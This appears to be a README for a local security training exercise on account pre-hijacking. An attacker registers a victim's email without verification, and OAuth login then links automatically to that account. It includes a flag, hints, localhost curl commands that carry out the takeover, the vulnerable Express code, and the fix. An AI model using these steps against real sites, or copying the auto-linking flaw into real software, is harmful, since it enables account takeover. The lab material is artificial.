# Account Takeover — Medium (Preemptive Unverified Email)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Medium — a well-documented real OAuth-integration pitfall

## Real-World Context

A well-known real pattern (documented across multiple OAuth security writeups): plain signup never verifies email ownership, so an attacker can register an account using a victim's email before the victim ever visits the site. When the real victim later signs in with "Login with Google" using that same (their own, legitimately owned) email, the app finds the pre-existing account and silently logs them into it — the attacker's original password still works on that same account forever after.

## Objective

Pre-create an account using `victim@company.com`, then simulate the victim signing in via Google with that same email. Prove both paths reach the same account.

Flag: `FLAG{preemptive_takeover_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 9002
```
Visit: `http://localhost:9002/login`

## Tools to Use

- **Burp Suite** — not strictly necessary here; this is more about understanding the account-linking logic than intercepting traffic. Two browser sessions (or one + curl) demonstrate it cleanly.
- **curl** — sign up, then hit the OAuth login endpoint, then check the dashboard.

## Hints

1. Sign up normally with an email and password of your choosing — notice nothing asks you to verify it.
2. Now visit the "Sign in with Google" link using that SAME email. What account does it land you in?
3. Confirm your original signup password STILL works on that account, even after "Google" also logs into it.

## Curl Hints

```bash
# Attacker pre-creates the account:
curl -X POST http://localhost:9002/signup -d "email=victim@company.com&password=attackerpassword123"

# "Victim" later does a real Google login with the same email:
curl -c victim.txt "http://localhost:9002/oauth/login?identity=victim@company.com"
curl -b victim.txt http://localhost:9002/dashboard

# Attacker's original password still works on the same account:
curl -c attacker.txt -X POST http://localhost:9002/login -d "email=victim@company.com&password=attackerpassword123"
curl -b attacker.txt http://localhost:9002/dashboard
```

## What's Actually Happening

```js
app.post('/signup', (req, res) => {
  // 🚨 no verification step — account is fully live immediately
  accounts[email] = { password, note: '(created via plain signup)' };
});

app.get('/oauth/login', (req, res) => {
  // 🚨 silently logs into any existing account with a matching email
  if (!accounts[identity]) accounts[identity] = { ... };
  sessions[sid] = identity;
});
```
Real fix: require email verification before an account is usable at all, and never auto-link a new OAuth login to an existing unverified account — either require the existing account's password to confirm ownership before linking, or treat it as a brand-new signup requiring its own verification.
